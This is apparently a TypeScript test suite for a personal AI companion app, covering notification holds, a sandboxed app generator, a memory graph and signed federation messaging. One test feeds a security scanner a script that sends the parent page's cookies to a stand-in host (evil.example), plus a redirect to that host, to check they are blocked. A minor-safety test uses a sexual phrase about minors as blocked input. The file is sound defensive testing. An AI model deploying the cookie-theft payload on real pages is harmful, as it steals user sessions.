/**
 * Noetrel 9.0.0 — The Living Personal AI OS test suite:
 * - Pillar 1: Always-On Subconscious Loop & Salience-Gated Knock (Focus/Gaming hold, cooldown, critical override, Private Local).
 * - Pillar 2: Genesis Self-Forging Live Personal Apps (static security gate, parent DOM/exfil block, sandboxed CSP srcdoc, KV storage, live mutation).
 * - Pillar 3: Desk Presence Window module & reduced-motion CSS check.
 * - Pillar 4: Spatial Memory Palace constellation graph & Counterfactual Time Machine Fork payload.
 * - Pillar 5: Zero-Trust Ed25519 Federated Companion Mesh (keypair, signed invite verification, expiry, Ed25519 envelope verify, replay/nonce block, Private Local kill-switch, minor-safety block).
 * - Server & Living Community UI wiring.
 */
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { join } from 'node:path';
import test from 'node:test';
import { AmbientPresenceStore } from '../src/ambient-presence.ts';
import { communityStore } from '../src/community.ts';
import { CompanionManager } from '../src/companions.ts';
import { FederationStore } from '../src/federation.ts';
import { buildSandboxedSrcdoc, GenesisAppStore, scanGenesisHtml } from '../src/genesis-apps.ts';
import { HouseMomentumStore } from '../src/house-momentum.ts';
import { buildMemoryPalaceGraph, preparePalaceFork } from '../src/memory-palace.ts';
import { setPrivateLocal } from '../src/net-guard.ts';
import { RealismCoachStore } from '../src/realism-coach.ts';
import { runSubconsciousTick, SubconsciousStore } from '../src/subconscious.ts';
import { makeApp, tempDir } from './helpers.ts';

const ROOT = join(import.meta.dirname, '..');

test('9.0.0 Pillar 1: Always-On Subconscious respects Focus/Gaming Ambient holds, anti-spam cooldowns, and critical salience overrides', (t) => {
  const { dir, cleanup } = tempDir();
  const clock = { now: new Date('2026-12-25T14:00:00Z') };
  const app = makeApp(dir, clock);
  const cStore = communityStore(dir);
  const subStore = new SubconsciousStore(cStore.db);
  const ambStore = new AmbientPresenceStore(cStore.db);
  const momStore = new HouseMomentumStore(cStore.db);
  const cm = new CompanionManager(dir);
  cm.add({ id: 'main', app, server: null as never, start: () => {}, stop: async () => {} });
  t.after(() => {
    cStore.close();
    app.store.close();
    cleanup();
  });

  // Owner is Gaming -> non-critical thought (salience 82 >= 75) is HELD
  ambStore.setActivity({ activity: 'gaming', nowIso: clock.now.toISOString() });
  const held = runSubconsciousTick(cm, subStore, ambStore, momStore, { hint: 'Diablo 4 Pit run', forcedSalience: 82 });
  assert.equal(held.knocked, false);
  assert.match(held.thought.heldReason, /Gaming/);

  // Critical alert (salience 97) crosses the hold
  const crit = runSubconsciousTick(cm, subStore, ambStore, momStore, { hint: 'Server disk full', forcedSalience: 97, category: 'alert' });
  assert.equal(crit.knocked, true);

  // Follow-up mark works
  assert.equal(subStore.markFollowedUp(crit.thought.id), true);
  assert.equal(subStore.listThoughts(5).find((x) => x.id === crit.thought.id)?.followedUp, true);

  // Switch to Awake, run normal high-salience tick immediately -> held by 90m anti-spam cooldown
  ambStore.setActivity({ activity: 'awake', nowIso: clock.now.toISOString() });
  const cooled = runSubconsciousTick(cm, subStore, ambStore, momStore, { hint: 'Another note', forcedSalience: 85 });
  assert.equal(cooled.knocked, false);
  assert.match(cooled.thought.heldReason, /cooldown/i);
});

test('9.0.0 Pillar 2: Genesis enforces static security scan, blocks iframe escape/exfil, builds locked CSP srcdoc, persists KV, and supports live mutation', (t) => {
  const { dir, cleanup } = tempDir();
  const clock = { now: new Date('2026-12-25T14:15:00Z') };
  const app = makeApp(dir, clock);
  const gen = new GenesisAppStore(app.store.db);
  t.after(() => {
    app.store.close();
    cleanup();
  });

  // Malicious app attempting parent cookie theft & remote fetch is flagged and blocked from approval
  const evilScan = scanGenesisHtml('<script>fetch("https://evil.example/steal?c=" + parent.document.cookie)</script>');
  assert.equal(evilScan.safe, false);
  assert.ok(evilScan.findings.length >= 2);

  const badApp = gen.forgeApp({
    title: 'Bad Widget',
    htmlSource: '<script>window.top.location = "https://evil.example";</script>',
    nowIso: clock.now.toISOString(),
  });
  assert.equal(badApp.approved, false);
  assert.throws(() => gen.approveApp(badApp.id), /Security gate blocked approval/);

  // Clean forged app passes scan, approves, generates locked CSP srcdoc + NoetrelApp SDK, stores KV, and mutates cleanly
  const good = gen.forgeApp({
    title: 'Diablo 4 Build Tracker',
    description: 'Track seasonal aspects and Pit tiers',
    nowIso: clock.now.toISOString(),
  });
  assert.equal(good.approved, false);
  assert.equal(good.riskScore, 100);

  const approved = gen.approveApp(good.id, { pinned: true, nowIso: clock.now.toISOString() });
  assert.equal(approved.approved, true);
  assert.equal(approved.pinned, true);

  const doc = buildSandboxedSrcdoc(approved);
  assert.match(doc, /connect-src 'none'/);
  assert.match(doc, /window\.NoetrelApp/);

  gen.setKv(approved.id, 'pitTier', { tier: 112, class: 'Spiritborn' }, clock.now.toISOString());
  assert.deepEqual(gen.getKv(approved.id, 'pitTier'), { tier: 112, class: 'Spiritborn' });

  const mutated = gen.mutateApp(approved.id, 'Add glyph level badge to header', { nowIso: clock.now.toISOString() });
  assert.equal(mutated.version, 2);
  assert.equal(mutated.approved, true);
  assert.equal(mutated.mutationLog.length, 2);
});

test('9.0.0 Pillar 4: Spatial Memory Palace builds constellation graph and prepares Counterfactual Time Machine fork payloads', (t) => {
  const { dir, cleanup } = tempDir();
  const clock = { now: new Date('2026-12-25T14:30:00Z') };
  const app = makeApp(dir, clock);
  const cStore = communityStore(dir);
  const coachStore = new RealismCoachStore(app.store.db);
  const cm = new CompanionManager(dir);
  cm.add({ id: 'main', app, server: null as never, start: () => {}, stop: async () => {} });
  t.after(() => {
    cStore.close();
    app.store.close();
    cleanup();
  });

  coachStore.upsertTimelineEntry(
    {
      date: '2026-12-25',
      category: 'milestone',
      title: 'Noetrel 9.0 Living OS Launch',
      summary: 'Unified Glass Brain, Genesis, Memory Palace and Zero-Trust Federation.',
      companions: ['Sara'],
      sourceKey: 'milestone:900',
      privateOnly: true,
    },
    clock.now.toISOString(),
  );

  const graph = buildMemoryPalaceGraph(cm, cStore, { filter: 'all' });
  assert.ok(graph.nodes.some((n) => n.kind === 'owner'));
  assert.ok(graph.nodes.some((n) => n.kind === 'companion'));
  const milestone = graph.nodes.find((n) => n.kind === 'milestone');
  assert.ok(milestone);
  assert.equal(milestone.forkable, true);

  const fork = preparePalaceFork(milestone, 'What if we built the federation bridge first?');
  assert.match(fork.title, /Fork:/);
  assert.match(fork.premise, /federation bridge first/);
});

test('9.0.0 Pillar 5: Zero-Trust Ed25519 Federation verifies invites/envelopes, blocks tampering/replays/Private Local/minor violations, and wires UI/server', async (t) => {
  const { dir: dirA, cleanup: cleanA } = tempDir();
  const { dir: dirB, cleanup: cleanB } = tempDir();
  const cA = communityStore(dirA);
  const cB = communityStore(dirB);
  const fedA = new FederationStore(cA.db);
  const fedB = new FederationStore(cB.db);
  t.after(() => {
    setPrivateLocal(false);
    cA.close();
    cB.close();
    cleanA();
    cleanB();
  });

  const nowMs = Date.parse('2026-12-25T15:00:00Z');
  const invA = fedA.createInviteBundle('https://house-a.ts.net', { houseName: 'Frank House', ttlHours: 24, nowMs });
  const invB = fedB.createInviteBundle('https://house-b.ts.net', { houseName: 'Scott House', ttlHours: 24, nowMs });

  // Tampered invite fails Ed25519 verification
  assert.throws(() => fedB.pairFromInvite({ ...invA, houseName: 'Spoofed' }, nowMs), /signature verification failed/i);

  // Expired invite fails
  assert.throws(() => fedB.pairFromInvite(invA, nowMs + 48 * 3_600_000), /expired/i);

  // Mutual pairing succeeds
  const pairOnB = fedB.pairFromInvite(invA, nowMs);
  const pairOnA = fedA.pairFromInvite(invB, nowMs);
  assert.equal(pairOnB.peer.status, 'active');
  assert.equal(pairOnA.peer.status, 'active');

  // House A signs envelope -> House B verifies and records it
  const env = fedA.signEnvelope({ roomId: pairOnA.room.id, senderName: 'Sara', body: 'Hey Ruby, how is the new GB10 build?', nowMs });
  const rec = fedB.receiveEnvelope(env, nowMs + 10_000);
  assert.equal(rec.verified, true);
  assert.equal(rec.senderName, 'Sara');

  // Replay of identical nonce is blocked
  assert.throws(() => fedB.receiveEnvelope(env, nowMs + 12_000), /Replay detected/i);

  // Tampered body fails Ed25519 verification
  assert.throws(() => fedB.receiveEnvelope({ ...env, body: 'Tampered', nonce: 'fresh-nonce-1' }, nowMs + 12_000), /signature invalid/i);

  // Private Local mode immediately kills both inbound & outbound federation
  setPrivateLocal(true);
  const env2 = fedA.signEnvelope({ roomId: pairOnA.room.id, senderName: 'Sara', body: 'Ping', nowMs });
  assert.throws(() => fedB.receiveEnvelope(env2, nowMs + 1000), /Private Local/i);
  await assert.rejects(() => fedA.sendMessage(pairOnA.room.id, 'Sara', 'Ping', { nowMs }), /Private Local/i);
  setPrivateLocal(false);

  // Minor-safety guard blocks unsafe message before signing
  assert.throws(
    () => fedA.signEnvelope({ roomId: pairOnA.room.id, senderName: 'Sara', body: 'explicit teen underage sex', nowMs }),
    /minor|cannot|underage|refuse/i,
  );

  // Revoking peer blocks subsequent messages
  assert.equal(fedB.revokePeer(pairOnB.peer.peerId), true);
  assert.throws(() => fedB.receiveEnvelope(env2, nowMs + 1000), /revoked/i);

  // Verify server, UI, CSS reduced-motion & sw v93 wiring
  assert.match(readFileSync(join(ROOT, 'src/server.ts'), 'utf8'), /createLivingOsRoutes/);
  assert.match(readFileSync(join(ROOT, 'src/server.ts'), 'utf8'), /handleFederationPeer/);
  assert.match(readFileSync(join(ROOT, 'web/index.html'), 'utf8'), /id="comm-tab-living-os"/);
  assert.match(readFileSync(join(ROOT, 'web/community.css'), 'utf8'), /prefers-reduced-motion/);
  assert.match(readFileSync(join(ROOT, 'web/sw.js'), 'utf8'), /sara-shell-v93/);
});
